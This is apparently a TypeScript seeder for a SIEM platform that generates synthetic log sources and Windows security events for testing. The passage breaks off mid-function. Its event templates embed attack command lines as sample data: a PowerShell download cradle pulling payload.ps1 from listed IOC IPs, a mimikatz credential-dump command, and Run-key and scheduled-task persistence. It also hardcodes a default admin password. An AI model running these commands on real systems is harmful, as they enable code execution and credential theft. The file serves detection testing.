/**
 * ExSIEM Mega Seeder v2 — full platform setup
 *
 * - 3000+ log sources across all source types
 * - 15 000+ events with rich rawPayload / normalizedPayload (ECS)
 * - UEBA/BLADE Windows behavior anomalies
 * - Offenses with tags, artifacts, IOC correlation
 * - SOAR playbook execution
 * - Fleet node heartbeats
 * - ExQL + tagging smoke-tests
 *
 * Run: DB_POOL_MAX=5 npx tsx --env-file=.env server/megaSeeder.ts
 *
 * #StumpIndustriesLLC;)
 */

import { db } from "./db";
import {
  users, logIngestionSources, securityLogs, offenses,
  iocEntries, uebaAnomalies, uebaUserProfiles, soarPlaybooks,
  soarPlaybookSteps, offenseArtifacts,
} from "@shared/schema";
import { eq, sql } from "drizzle-orm";
import { randomUUID } from "crypto";

// ─── Config ──────────────────────────────────────────────────────────────────

const ADMIN_TENANT_ID = "913a6368-33b2-4f5a-a15f-5cfa248d5a48";
const BASE_URL        = "http://localhost:5000";

const IOC_IPS = [
  "185.220.101.45","91.108.56.200","5.188.206.14","45.142.212.100",
  "194.165.16.11","23.106.223.55","198.98.56.149","162.247.72.201",
  "185.100.87.202","104.244.79.6","176.10.99.200","199.87.154.255",
];
const GOOD_IPS = [
  "10.0.1.10","10.0.1.20","10.0.2.15","10.0.3.50",
  "192.168.1.100","192.168.1.200","172.16.0.5","10.10.0.50",
  "10.20.0.100","172.16.10.5","10.0.4.25","192.168.2.10",
];
const WIN_USERS = [
  "jsmith","adavis","bwilson","cmartin","dlee",
  "ejohnson","fmiller","gwang","hgarcia","ijones",
  "kmurphy","lchang","mthomas","nanderson","opatel",
];
const DOMAINS = ["corp.local","internal.corp","ad.company.com","enterprise.net"];
const SITES   = ["nyc","lon","fra","sgp","chi","lax","tok","syd","par","ams","dal","sea"];
const ENVS    = ["prod","corp","dmz","staging","dev","guest","mgmt"];

// ─── Helpers ─────────────────────────────────────────────────────────────────

function rnd<T>(arr: T[]): T { return arr[Math.floor(Math.random() * arr.length)]; }
function rndInt(min: number, max: number) { return Math.floor(Math.random() * (max - min + 1)) + min; }
function rndHex(len: number) { return Array.from({length: len}, () => Math.floor(Math.random()*16).toString(16)).join(""); }
function rndSHA256() { return rndHex(64); }
function rndMD5()    { return rndHex(32); }
function rndSHA1()   { return rndHex(40); }

async function adminLogin(): Promise<string> {
  const r = await fetch(`${BASE_URL}/api/auth/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "admin@exsiem.local", password: "Admin1234!" }),
  });
  if (!r.ok) return "";
  const c = r.headers.get("set-cookie") ?? "";
  return c.split(";")[0] ?? "";
}

// ─── Log Source Templates — total instances ≥ 3000 ───────────────────────────

type Template = { namePrefix: string; sourceType: string; category: string; vendor: string; count: number; tags: string[] };

const LOG_SOURCE_TEMPLATES: Template[] = [
  // Firewall
  { namePrefix:"palo_alto_fw",       sourceType:"syslog_tcp",  category:"firewall",      vendor:"Palo Alto Networks",    count:40, tags:["firewall","network","ngfw"] },
  { namePrefix:"fortinet_fw",        sourceType:"syslog_tcp",  category:"firewall",      vendor:"Fortinet FortiGate",    count:35, tags:["firewall","network"] },
  { namePrefix:"cisco_asa",          sourceType:"syslog_udp",  category:"firewall",      vendor:"Cisco ASA",             count:30, tags:["firewall","network","cisco"] },
  { namePrefix:"checkpoint_fw",      sourceType:"syslog_tls",  category:"firewall",      vendor:"Check Point",           count:25, tags:["firewall","network"] },
  { namePrefix:"pfsense",            sourceType:"syslog_udp",  category:"firewall",      vendor:"pfSense",               count:20, tags:["firewall","network","oss"] },
  { namePrefix:"juniper_srx",        sourceType:"syslog_tcp",  category:"firewall",      vendor:"Juniper SRX",           count:20, tags:["firewall","network","juniper"] },
  { namePrefix:"sonicwall",          sourceType:"syslog_udp",  category:"firewall",      vendor:"SonicWall",             count:15, tags:["firewall","network"] },
  { namePrefix:"barracuda_fw",       sourceType:"syslog_tcp",  category:"firewall",      vendor:"Barracuda",             count:12, tags:["firewall","network"] },
  { namePrefix:"watchguard",         sourceType:"syslog_udp",  category:"firewall",      vendor:"WatchGuard",            count:12, tags:["firewall","network"] },
  { namePrefix:"sophos_xg",          sourceType:"syslog_tls",  category:"firewall",      vendor:"Sophos XG",             count:15, tags:["firewall","network","utm"] },
  { namePrefix:"cisco_ftd",          sourceType:"syslog_tcp",  category:"firewall",      vendor:"Cisco FTD",             count:20, tags:["firewall","network","cisco","ngfw"] },
  { namePrefix:"opnsense",           sourceType:"syslog_udp",  category:"firewall",      vendor:"OPNsense",              count:10, tags:["firewall","network","oss"] },
  // IDS/IPS
  { namePrefix:"suricata_ids",       sourceType:"syslog_tcp",  category:"ids_ips",       vendor:"Suricata",              count:30, tags:["ids","ips","network","oss"] },
  { namePrefix:"snort_ids",          sourceType:"syslog_udp",  category:"ids_ips",       vendor:"Snort",                 count:20, tags:["ids","ips","network","cisco"] },
  { namePrefix:"zeek_ids",           sourceType:"beats",       category:"ids_ips",       vendor:"Zeek",                  count:20, tags:["ids","network","oss"] },
  { namePrefix:"darktrace",          sourceType:"cloud_api",   category:"ids_ips",       vendor:"Darktrace",             count:10, tags:["ids","ai","network"] },
  { namePrefix:"vectra_ai",          sourceType:"cloud_api",   category:"ids_ips",       vendor:"Vectra AI",             count:10, tags:["ids","ndr","ai"] },
  { namePrefix:"extrahop",           sourceType:"cloud_api",   category:"ids_ips",       vendor:"ExtraHop",              count:10, tags:["ndr","network"] },
  { namePrefix:"cisco_stealthwatch", sourceType:"syslog_tcp",  category:"ids_ips",       vendor:"Cisco Stealthwatch",    count:12, tags:["ndr","cisco","network"] },
  // EDR
  { namePrefix:"crowdstrike_edr",    sourceType:"agent",       category:"edr",           vendor:"CrowdStrike",           count:60, tags:["edr","endpoint","xdr"] },
  { namePrefix:"ms_defender_edr",    sourceType:"agent",       category:"edr",           vendor:"Microsoft Defender",    count:55, tags:["edr","endpoint","windows","microsoft"] },
  { namePrefix:"sentinelone",        sourceType:"agent",       category:"edr",           vendor:"SentinelOne",           count:45, tags:["edr","endpoint"] },
  { namePrefix:"carbon_black",       sourceType:"agent",       category:"edr",           vendor:"VMware Carbon Black",   count:30, tags:["edr","endpoint"] },
  { namePrefix:"cylance",            sourceType:"agent",       category:"edr",           vendor:"Cylance",               count:20, tags:["edr","endpoint","ai"] },
  { namePrefix:"cortex_xdr",         sourceType:"agent",       category:"edr",           vendor:"Palo Alto Cortex XDR",  count:25, tags:["edr","endpoint","xdr"] },
  { namePrefix:"elastic_edr",        sourceType:"beats",       category:"edr",           vendor:"Elastic Security",      count:20, tags:["edr","endpoint","oss"] },
  { namePrefix:"bitdefender",        sourceType:"agent",       category:"edr",           vendor:"Bitdefender GravityZone",count:15,tags:["edr","endpoint"] },
  { namePrefix:"eset_endpoint",      sourceType:"agent",       category:"edr",           vendor:"ESET",                  count:12, tags:["edr","endpoint"] },
  { namePrefix:"trend_apex",         sourceType:"agent",       category:"edr",           vendor:"Trend Micro Apex One",  count:15, tags:["edr","endpoint"] },
  // Windows Endpoint
  { namePrefix:"winlog_dc",          sourceType:"agent",       category:"windows",       vendor:"Microsoft",             count:25, tags:["windows","endpoint","ad","dc"] },
  { namePrefix:"winlog_srv",         sourceType:"agent",       category:"windows",       vendor:"Microsoft",             count:40, tags:["windows","endpoint","server"] },
  { namePrefix:"winlog_ws",          sourceType:"agent",       category:"windows",       vendor:"Microsoft",             count:60, tags:["windows","endpoint","workstation"] },
  { namePrefix:"sysmon",             sourceType:"agent",       category:"windows",       vendor:"Microsoft Sysinternals",count:45, tags:["windows","sysmon","endpoint"] },
  { namePrefix:"winrm",              sourceType:"agent",       category:"windows",       vendor:"Microsoft",             count:20, tags:["windows","remote-management"] },
  { namePrefix:"powershell_log",     sourceType:"agent",       category:"windows",       vendor:"Microsoft",             count:30, tags:["windows","powershell","endpoint"] },
  { namePrefix:"ms_defender_av",     sourceType:"agent",       category:"windows",       vendor:"Microsoft",             count:30, tags:["windows","antivirus","av"] },
  { namePrefix:"windows_dns",        sourceType:"agent",       category:"windows",       vendor:"Microsoft DNS",         count:15, tags:["windows","dns","server"] },
  { namePrefix:"windows_dhcp",       sourceType:"agent",       category:"windows",       vendor:"Microsoft DHCP",        count:10, tags:["windows","dhcp","server"] },
  // Linux
  { namePrefix:"linux_server",       sourceType:"syslog_tcp",  category:"linux",         vendor:"Linux",                 count:40, tags:["linux","server"] },
  { namePrefix:"linux_auditd",       sourceType:"beats",       category:"linux",         vendor:"Auditd",                count:30, tags:["linux","audit"] },
  { namePrefix:"linux_docker",       sourceType:"beats",       category:"linux",         vendor:"Docker",                count:20, tags:["linux","container"] },
  { namePrefix:"linux_k8s",          sourceType:"beats",       category:"linux",         vendor:"Kubernetes",            count:20, tags:["linux","k8s","container"] },
  { namePrefix:"linux_ufw",          sourceType:"syslog_udp",  category:"linux",         vendor:"Ubuntu UFW",            count:15, tags:["linux","firewall"] },
  { namePrefix:"rhel_audit",         sourceType:"beats",       category:"linux",         vendor:"Red Hat",               count:20, tags:["linux","audit","rhel"] },
  { namePrefix:"linux_auth",         sourceType:"syslog_tcp",  category:"linux",         vendor:"Linux PAM",             count:25, tags:["linux","auth","pam"] },
  // Cloud
  { namePrefix:"aws_cloudtrail",     sourceType:"cloud_api",   category:"cloud",         vendor:"AWS",                   count:25, tags:["aws","cloud","audit"] },
  { namePrefix:"aws_guardduty",      sourceType:"cloud_api",   category:"cloud",         vendor:"AWS",                   count:15, tags:["aws","cloud","threat-detection"] },
  { namePrefix:"aws_config",         sourceType:"cloud_api",   category:"cloud",         vendor:"AWS",                   count:10, tags:["aws","cloud","compliance"] },
  { namePrefix:"aws_waf",            sourceType:"cloud_api",   category:"cloud",         vendor:"AWS WAF",               count:10, tags:["aws","cloud","waf"] },
  { namePrefix:"azure_monitor",      sourceType:"cloud_api",   category:"cloud",         vendor:"Microsoft Azure",       count:20, tags:["azure","cloud"] },
  { namePrefix:"azure_ad",           sourceType:"cloud_api",   category:"cloud",         vendor:"Azure AD",              count:15, tags:["azure","cloud","identity"] },
  { namePrefix:"azure_sentinel",     sourceType:"cloud_api",   category:"cloud",         vendor:"Microsoft Sentinel",    count:10, tags:["azure","cloud","siem"] },
  { namePrefix:"gcp_logs",           sourceType:"cloud_api",   category:"cloud",         vendor:"Google Cloud",          count:15, tags:["gcp","cloud"] },
  { namePrefix:"gcp_scc",            sourceType:"cloud_api",   category:"cloud",         vendor:"Google SCC",            count:8,  tags:["gcp","cloud","security"] },
  { namePrefix:"okta",               sourceType:"cloud_api",   category:"cloud",         vendor:"Okta",                  count:15, tags:["okta","cloud","identity"] },
  { namePrefix:"m365_defender",      sourceType:"cloud_api",   category:"cloud",         vendor:"Microsoft 365",         count:15, tags:["m365","cloud","edr"] },
  { namePrefix:"salesforce_log",     sourceType:"cloud_api",   category:"cloud",         vendor:"Salesforce",            count:8,  tags:["cloud","saas","crm"] },
  // Web
  { namePrefix:"nginx_web",          sourceType:"beats",       category:"web",           vendor:"NGINX",                 count:25, tags:["web","nginx"] },
  { namePrefix:"apache_web",         sourceType:"beats",       category:"web",           vendor:"Apache HTTPD",          count:20, tags:["web","apache"] },
  { namePrefix:"iis_web",            sourceType:"file_watch",  category:"web",           vendor:"Microsoft IIS",         count:20, tags:["web","iis","windows"] },
  { namePrefix:"f5_lb",              sourceType:"syslog_tcp",  category:"web",           vendor:"F5 BIG-IP",             count:15, tags:["web","loadbalancer"] },
  { namePrefix:"waf_cloudflare",     sourceType:"cloud_api",   category:"web",           vendor:"Cloudflare WAF",        count:12, tags:["web","waf","cloud"] },
  { namePrefix:"waf_akamai",         sourceType:"cloud_api",   category:"web",           vendor:"Akamai WAF",            count:10, tags:["web","waf","cdn"] },
  { namePrefix:"haproxy",            sourceType:"syslog_tcp",  category:"web",           vendor:"HAProxy",               count:10, tags:["web","loadbalancer","oss"] },
  { namePrefix:"traefik",            sourceType:"beats",       category:"web",           vendor:"Traefik",               count:8,  tags:["web","proxy","k8s"] },
  // Auth/Identity
  { namePrefix:"ad_dc",              sourceType:"agent",       category:"identity",      vendor:"Microsoft AD",          count:20, tags:["identity","ad","windows"] },
  { namePrefix:"ldap_srv",           sourceType:"syslog_tcp",  category:"identity",      vendor:"OpenLDAP",              count:12, tags:["identity","ldap"] },
  { namePrefix:"radius_srv",         sourceType:"syslog_udp",  category:"identity",      vendor:"FreeRADIUS",            count:12, tags:["identity","radius","auth"] },
  { namePrefix:"duo_mfa",            sourceType:"cloud_api",   category:"identity",      vendor:"Duo Security",          count:10, tags:["identity","mfa","cloud"] },
  { namePrefix:"cyberark_pam",       sourceType:"syslog_tls",  category:"identity",      vendor:"CyberArk",              count:8,  tags:["identity","pam","privileged"] },
  { namePrefix:"beyondtrust",        sourceType:"syslog_tls",  category:"identity",      vendor:"BeyondTrust",           count:8,  tags:["identity","pam","privileged"] },
  { namePrefix:"hashicorp_vault",    sourceType:"agent",       category:"identity",      vendor:"HashiCorp Vault",       count:8,  tags:["identity","secrets","pam"] },
  { namePrefix:"ping_identity",      sourceType:"cloud_api",   category:"identity",      vendor:"Ping Identity",         count:8,  tags:["identity","sso","cloud"] },
  // Email
  { namePrefix:"ms_exchange",        sourceType:"agent",       category:"email",         vendor:"Microsoft Exchange",    count:15, tags:["email","exchange","windows"] },
  { namePrefix:"proofpoint",         sourceType:"cloud_api",   category:"email",         vendor:"Proofpoint",            count:10, tags:["email","cloud","security"] },
  { namePrefix:"mimecast",           sourceType:"cloud_api",   category:"email",         vendor:"Mimecast",              count:8,  tags:["email","cloud","security"] },
  { namePrefix:"google_workspace",   sourceType:"cloud_api",   category:"email",         vendor:"Google Workspace",      count:10, tags:["email","cloud","google"] },
  { namePrefix:"barracuda_email",    sourceType:"cloud_api",   category:"email",         vendor:"Barracuda Email",       count:8,  tags:["email","cloud","security"] },
  { namePrefix:"ms_defender_email",  sourceType:"cloud_api",   category:"email",         vendor:"Microsoft Defender",    count:8,  tags:["email","cloud","microsoft"] },
  // Database
  { namePrefix:"mssql_db",           sourceType:"agent",       category:"database",      vendor:"Microsoft SQL Server",  count:20, tags:["database","mssql"] },
  { namePrefix:"oracle_db",          sourceType:"syslog_tcp",  category:"database",      vendor:"Oracle DB",             count:15, tags:["database","oracle"] },
  { namePrefix:"mysql_db",           sourceType:"beats",       category:"database",      vendor:"MySQL",                 count:15, tags:["database","mysql"] },
  { namePrefix:"postgresql_db",      sourceType:"beats",       category:"database",      vendor:"PostgreSQL",            count:12, tags:["database","postgresql","oss"] },
  { namePrefix:"mongodb",            sourceType:"beats",       category:"database",      vendor:"MongoDB",               count:10, tags:["database","nosql"] },
  { namePrefix:"redis",              sourceType:"beats",       category:"database",      vendor:"Redis",                 count:8,  tags:["database","cache","nosql"] },
  { namePrefix:"elasticsearch",      sourceType:"beats",       category:"database",      vendor:"Elasticsearch",         count:8,  tags:["database","search","nosql"] },
  // Network Infra
  { namePrefix:"cisco_switch",       sourceType:"syslog_udp",  category:"network_infra", vendor:"Cisco Switch",          count:35, tags:["network","switch","cisco"] },
  { namePrefix:"cisco_router",       sourceType:"syslog_udp",  category:"network_infra", vendor:"Cisco Router",          count:20, tags:["network","router","cisco"] },
  { namePrefix:"aruba_wifi",         sourceType:"syslog_udp",  category:"network_infra", vendor:"Aruba Networks",        count:18, tags:["network","wifi","aruba"] },
  { namePrefix:"netflow",            sourceType:"kafka",       category:"network_infra", vendor:"NetFlow",               count:20, tags:["network","netflow","flow"] },
  { namePrefix:"arista_switch",      sourceType:"syslog_udp",  category:"network_infra", vendor:"Arista",                count:15, tags:["network","switch","arista"] },
  { namePrefix:"hp_switch",          sourceType:"syslog_udp",  category:"network_infra", vendor:"HP ProCurve",           count:12, tags:["network","switch","hp"] },
  { namePrefix:"juniper_ex",         sourceType:"syslog_tcp",  category:"network_infra", vendor:"Juniper EX",            count:12, tags:["network","switch","juniper"] },
  { namePrefix:"meraki",             sourceType:"cloud_api",   category:"network_infra", vendor:"Cisco Meraki",          count:15, tags:["network","cloud","cisco"] },
  // DNS Security
  { namePrefix:"infoblox_dns",       sourceType:"syslog_tcp",  category:"dns",           vendor:"Infoblox",              count:12, tags:["dns","security","network"] },
  { namePrefix:"cisco_umbrella",     sourceType:"cloud_api",   category:"dns",           vendor:"Cisco Umbrella",        count:10, tags:["dns","cloud","cisco"] },
  { namePrefix:"cloudflare_dns",     sourceType:"cloud_api",   category:"dns",           vendor:"Cloudflare DNS",        count:8,  tags:["dns","cloud"] },
  { namePrefix:"windows_dns_log",    sourceType:"agent",       category:"dns",           vendor:"Microsoft DNS",         count:15, tags:["dns","windows","server"] },
  // Zero Trust / CASB
  { namePrefix:"zscaler_zia",        sourceType:"cloud_api",   category:"zero_trust",    vendor:"Zscaler ZIA",           count:12, tags:["zero-trust","cloud","proxy"] },
  { namePrefix:"zscaler_zpa",        sourceType:"cloud_api",   category:"zero_trust",    vendor:"Zscaler ZPA",           count:10, tags:["zero-trust","cloud","ztna"] },
  { namePrefix:"netskope",           sourceType:"cloud_api",   category:"zero_trust",    vendor:"Netskope",              count:10, tags:["casb","cloud","dlp"] },
  { namePrefix:"cloudflare_gw",      sourceType:"cloud_api",   category:"zero_trust",    vendor:"Cloudflare Gateway",    count:8,  tags:["zero-trust","cloud","proxy"] },
  { namePrefix:"prisma_access",      sourceType:"cloud_api",   category:"zero_trust",    vendor:"Palo Alto Prisma",      count:8,  tags:["zero-trust","cloud","sase"] },
  // Container / K8s
  { namePrefix:"aqua_security",      sourceType:"agent",       category:"container",     vendor:"Aqua Security",         count:10, tags:["container","k8s","security"] },
  { namePrefix:"falco",              sourceType:"beats",       category:"container",     vendor:"Falco",                 count:10, tags:["container","k8s","oss"] },
  { namePrefix:"sysdig",             sourceType:"agent",       category:"container",     vendor:"Sysdig",                count:8,  tags:["container","k8s","security"] },
  { namePrefix:"prisma_cloud",       sourceType:"cloud_api",   category:"container",     vendor:"Prisma Cloud",          count:8,  tags:["container","cloud","cspm"] },
  { namePrefix:"k8s_audit",          sourceType:"beats",       category:"container",     vendor:"Kubernetes",            count:15, tags:["k8s","audit","container"] },
  // Vulnerability
  { namePrefix:"nessus_vuln",        sourceType:"cloud_api",   category:"vulnerability", vendor:"Tenable Nessus",        count:10, tags:["vuln","scanner"] },
  { namePrefix:"qualys_vm",          sourceType:"cloud_api",   category:"vulnerability", vendor:"Qualys VM",             count:10, tags:["vuln","scanner","cloud"] },
  { namePrefix:"rapid7_nexpose",     sourceType:"cloud_api",   category:"vulnerability", vendor:"Rapid7 Nexpose",        count:8,  tags:["vuln","scanner"] },
  { namePrefix:"tenable_io",         sourceType:"cloud_api",   category:"vulnerability", vendor:"Tenable.io",            count:8,  tags:["vuln","scanner","cloud"] },
  // DLP
  { namePrefix:"symantec_dlp",       sourceType:"syslog_tls",  category:"dlp",           vendor:"Symantec DLP",          count:8,  tags:["dlp","data-protection"] },
  { namePrefix:"forcepoint_dlp",     sourceType:"syslog_tcp",  category:"dlp",           vendor:"Forcepoint DLP",        count:6,  tags:["dlp","data-protection"] },
  { namePrefix:"ms_purview",         sourceType:"cloud_api",   category:"dlp",           vendor:"Microsoft Purview",     count:8,  tags:["dlp","cloud","microsoft"] },
  // SCADA / OT / IoT
  { namePrefix:"scada_hist",         sourceType:"kafka",       category:"ot_scada",      vendor:"OSIsoft PI",            count:8,  tags:["ot","scada","ics"] },
  { namePrefix:"ics_gateway",        sourceType:"syslog_tcp",  category:"ot_scada",      vendor:"Claroty",               count:6,  tags:["ot","ics","gateway"] },
  { namePrefix:"iot_gateway",        sourceType:"kafka",       category:"iot",           vendor:"Generic IoT",           count:8,  tags:["iot","mqtt","gateway"] },
  { namePrefix:"dragos",             sourceType:"syslog_tcp",  category:"ot_scada",      vendor:"Dragos",                count:5,  tags:["ot","ics","ids"] },
  // SD-WAN
  { namePrefix:"cisco_viptela",      sourceType:"syslog_tcp",  category:"sdwan",         vendor:"Cisco Viptela",         count:8,  tags:["sdwan","network","cisco"] },
  { namePrefix:"vmware_velocloud",   sourceType:"cloud_api",   category:"sdwan",         vendor:"VMware VeloCloud",      count:6,  tags:["sdwan","network","vmware"] },
  // Backup / DR
  { namePrefix:"veeam_backup",       sourceType:"agent",       category:"backup",        vendor:"Veeam",                 count:10, tags:["backup","dr"] },
  { namePrefix:"commvault",          sourceType:"agent",       category:"backup",        vendor:"CommVault",             count:6,  tags:["backup","dr"] },
  { namePrefix:"acronis",            sourceType:"agent",       category:"backup",        vendor:"Acronis",               count:6,  tags:["backup","dr"] },
  // MDM
  { namePrefix:"intune_mdm",         sourceType:"cloud_api",   category:"mdm",           vendor:"Microsoft Intune",      count:10, tags:["mdm","mobile","microsoft"] },
  { namePrefix:"jamf_pro",           sourceType:"cloud_api",   category:"mdm",           vendor:"Jamf Pro",              count:8,  tags:["mdm","mobile","macos"] },
  // Deception
  { namePrefix:"attivo_deception",   sourceType:"syslog_tls",  category:"deception",     vendor:"Attivo Networks",       count:6,  tags:["deception","honeypot"] },
  // Custom
  { namePrefix:"webhook_custom",     sourceType:"webhook",     category:"custom",        vendor:"Custom",                count:20, tags:["webhook","custom"] },
  { namePrefix:"kafka_stream",       sourceType:"kafka",       category:"custom",        vendor:"Apache Kafka",          count:15, tags:["kafka","stream","custom"] },
  { namePrefix:"beats_custom",       sourceType:"beats",       category:"custom",        vendor:"Elastic Beats",         count:15, tags:["beats","custom"] },
];

// ─── Step 1 — Ensure 3000+ log sources ───────────────────────────────────────

async function ensureLogSources(tenantId: string): Promise<void> {
  const templateTotal = LOG_SOURCE_TEMPLATES.reduce((s,t)=>s+t.count,0);
  console.log(`📋 Ensuring log sources (templates define ${templateTotal} instances)...`);

  const existing = await db.select({ name: logIngestionSources.name })
    .from(logIngestionSources).where(eq(logIngestionSources.tenantId, tenantId));
  const existingNames = new Set(existing.map((s: any) => s.name));
  console.log(`  Existing: ${existingNames.size}`);

  const toInsert: any[] = [];
  for (const tmpl of LOG_SOURCE_TEMPLATES) {
    for (let i = 0; i < tmpl.count; i++) {
      const name = `${tmpl.namePrefix}-${String(i + 1).padStart(3, "0")}`;
      if (existingNames.has(name)) continue;
      toInsert.push({
        id: randomUUID(), tenantId, name,
        sourceType: tmpl.sourceType as any,
        description: `${tmpl.vendor} | category:${tmpl.category} | ${tmpl.tags.join(",")}`,
        webhookToken: `tok_${randomUUID().replace(/-/g,"")}`,
        parserConfig: { vendor: tmpl.vendor, category: tmpl.category, tags: tmpl.tags } as any,
        status: "active" as any, isEnabled: true,
        eventsReceived: rndInt(1000, 500000),
        lastEventAt: new Date(Date.now() - rndInt(0, 3600_000)),
        createdAt: new Date(), updatedAt: new Date(),
      });
    }
  }

  if (toInsert.length > 0) {
    for (let i = 0; i < toInsert.length; i += 100)
      await db.insert(logIngestionSources).values(toInsert.slice(i, i+100)).onConflictDoNothing();
    console.log(`  ✓ Created ${toInsert.length} new sources`);
  } else {
    console.log(`  ✓ All sources already exist`);
  }

  const total = (await db.execute(sql`SELECT COUNT(*) AS c FROM log_ingestion_sources WHERE tenant_id=${tenantId}`)) as any;
  console.log(`  📊 Total: ${total.rows?.[0]?.c}`);
}

// ─── Event Generators ─────────────────────────────────────────────────────────

function makeWindowsLog(tenantId: string, sourceId: string, sourceName: string, ts?: Date): any {
  const now     = ts ?? new Date();
  const user    = rnd(WIN_USERS);
  const domain  = rnd(DOMAINS);
  const isAtk   = Math.random() < 0.35;
  const isIoc   = Math.random() < 0.12;
  const srcIp   = isIoc ? rnd(IOC_IPS) : rnd(GOOD_IPS);
  const dstIp   = rnd(GOOD_IPS);
  const pid     = rndInt(1000, 65535);
  const ppid    = rndInt(400, 999);
  const sha256  = rndSHA256();
  const md5     = rndMD5();
  const sha1    = rndSHA1();
  const ws      = `WS-${rndInt(1, 100)}`;

  type WTmpl = { eid:number; ch:string; lvl:"error"|"warn"|"info"|"debug"; cat:string; action:string; outcome:string; proc:string; pproc:string; cmd:string; regKey?:string; filePath?:string; lt?:number; msg:string };

  const templates: WTmpl[] = [
    { eid:4624, ch:"Security", lvl:"info", cat:"authentication", action:"logged-in", outcome:"success", lt:3,
      proc:"NtLmSsp", pproc:"lsass.exe", cmd:"",
      msg:`eventid=4624 subject=SYSTEM account=${user}@${domain} logon_type=3 src_ip=${srcIp} workstation=${ws} process=NtLmSsp` },
    { eid:4625, ch:"Security", lvl:"warn", cat:"authentication", action:"logged-in", outcome:"failure", lt:3,
      proc:"NtLmSsp", pproc:"lsass.exe", cmd:"",
      msg:`eventid=4625 account=${user}@${domain} failure_reason=0xC000006A logon_type=3 src_ip=${srcIp} workstation=${ws} attempt=${rndInt(1,15)}` },
    { eid:4688, ch:"Security", lvl:isAtk?"error":"info", cat:"process", action:"process-started", outcome:"success",
      proc:isAtk?"C:\\Windows\\Temp\\mimikatz.exe":"C:\\Windows\\System32\\cmd.exe",
      pproc:"explorer.exe", cmd:isAtk?`"mimikatz.exe privilege::debug sekurlsa::logonpasswords"`:`"cmd.exe /c whoami"`,
      msg:`eventid=4688 new_process=${isAtk?"mimikatz.exe":"cmd.exe"} cmdline="${isAtk?"sekurlsa::logonpasswords":"ipconfig /all"}" user=${user} parent=explorer.exe pid=${pid}` },
    { eid:1, ch:"Microsoft-Windows-Sysmon/Operational", lvl:isAtk?"error":"info", cat:"process", action:"process-started", outcome:"success",
      proc:isAtk?"C:\\Windows\\Temp\\payload.exe":"C:\\Windows\\System32\\powershell.exe",
      pproc:isAtk?"OUTLOOK.EXE":"explorer.exe",
      cmd:isAtk?`IEX (New-Object Net.WebClient).DownloadString('http://${rnd(IOC_IPS)}/payload.ps1')`:"Get-Process | Where CPU -gt 50",
      filePath:isAtk?"C:\\Windows\\Temp\\payload.exe":"C:\\Windows\\System32\\powershell.exe",
      msg:`eventid=1 image=${isAtk?"payload.exe":"powershell.exe"} cmdline="${isAtk?"IEX download cradle":"Get-Process"}" user=${user} parent=${isAtk?"OUTLOOK.EXE":"explorer.exe"} pid=${pid} sha256=${sha256} md5=${md5}` },
    { eid:3, ch:"Microsoft-Windows-Sysmon/Operational", lvl:"info", cat:"network", action:"network-connection-detected", outcome:"success",
      proc:"C:\\Windows\\System32\\svchost.exe", pproc:"services.exe", cmd:"",
      msg:`eventid=3 image=svchost.exe src_ip=${srcIp} src_port=${rndInt(49000,65000)} dst_ip=${rnd([...GOOD_IPS,...IOC_IPS.slice(0,2)])} dst_port=${rnd([80,443,445,3389,4444])} user=${user}` },
    { eid:11, ch:"Microsoft-Windows-Sysmon/Operational", lvl:isAtk?"error":"info", cat:"file", action:"file-created", outcome:"success",
      proc:isAtk?"C:\\Windows\\Temp\\dropper.exe":"C:\\Windows\\System32\\notepad.exe",
      pproc:"explorer.exe", cmd:"",
      filePath:isAtk?`C:\\Users\\${user}\\AppData\\Roaming\\${rndHex(8)}.exe`:`C:\\Users\\${user}\\Documents\\report.docx`,
      msg:`eventid=11 image=${isAtk?"dropper.exe":"notepad.exe"} target_filename=${isAtk?"AppData\\Roaming\\payload.exe":"Documents\\report.docx"} user=${user}` },
    { eid:13, ch:"Microsoft-Windows-Sysmon/Operational", lvl:isAtk?"error":"warn", cat:"registry", action:"registry-value-set", outcome:"success",
      proc:isAtk?"C:\\Temp\\malware.exe":"C:\\Windows\\regedit.exe",
      pproc:"explorer.exe", cmd:"",
      regKey:isAtk?"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater":"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon",
      msg:`eventid=13 event_type=SetValue target_object=${isAtk?"HKLM\\Run\\Updater":"HKLM\\Winlogon"} details=${isAtk?"C:\\Temp\\evil.exe":"/buildlab"} user=${user}` },
    { eid:4776, ch:"Security", lvl:"warn", cat:"authentication", action:"credential-validated", outcome:isAtk?"failure":"success", lt:3,
      proc:"NtLmSsp", pproc:"lsass.exe", cmd:"",
      msg:`eventid=4776 package=MICROSOFT_AUTHENTICATION_PACKAGE_V1_0 account=${user} workstation=DC01 error_code=${isAtk?"0xC0000064":"0x0"} src_ip=${srcIp}` },
    { eid:4698, ch:"Security", lvl:isAtk?"error":"info", cat:"process", action:"scheduled-task-created", outcome:"success",
      proc:"taskschd.exe", pproc:"svchost.exe", cmd:"",
      msg:`eventid=4698 user=${user} task_name=${isAtk?"\\Microsoft\\Windows\\Update\\Updater":"\\Defrag\\ScheduledDefrag"} command=${isAtk?"cscript.exe C:\\Temp\\payload.js":"defrag.exe /E"}` },
    { eid:7045, ch:"System", lvl:isAtk?"error":"info", cat:"process", action:"service-installed", outcome:"success",
      proc:isAtk?"C:\\Temp\\svc.exe":"C:\\Windows\\System32\\spoolsv.exe",
      pproc:"services.exe", cmd:"",
      msg:`eventid=7045 service_name=${isAtk?"W32Srv":"PrintSpooler"} file=${isAtk?"C:\\Temp\\svc.exe":"spoolsv.exe"} start_type=auto account=LocalSystem user=${user}` },
  ];

  const t = rnd(templates);

  const rawPayload = {
    EventID: t.eid, Channel: t.ch,
    SubjectUserName: user, SubjectDomainName: domain.split(".")[0].toUpperCase(),
    TargetUserName: user, TargetDomainName: domain.split(".")[0].toUpperCase(),
    IpAddress: srcIp, WorkstationName: ws,
    ProcessName: t.proc, NewProcessName: t.proc,
    ParentProcessName: t.pproc, ParentImage: t.pproc,
    CommandLine: t.cmd, LogonType: t.lt,
    TargetObject: t.regKey, TargetFilename: t.filePath,
    Hashes: `SHA256=${sha256},MD5=${md5},SHA1=${sha1}`,
    ProcessId: pid, ParentProcessId: ppid,
    ComputerName: ws,
  };

  const normalizedPayload = {
    event: { id: String(t.eid), action: t.action, outcome: t.outcome,
             category: [t.cat], module: "windows", provider: t.ch,
             dataset: `windows.${t.ch.toLowerCase().replace(/[^a-z]/g,"_")}` },
    user: { name: user, domain: domain.split(".")[0].toUpperCase(), target: { name: user } },
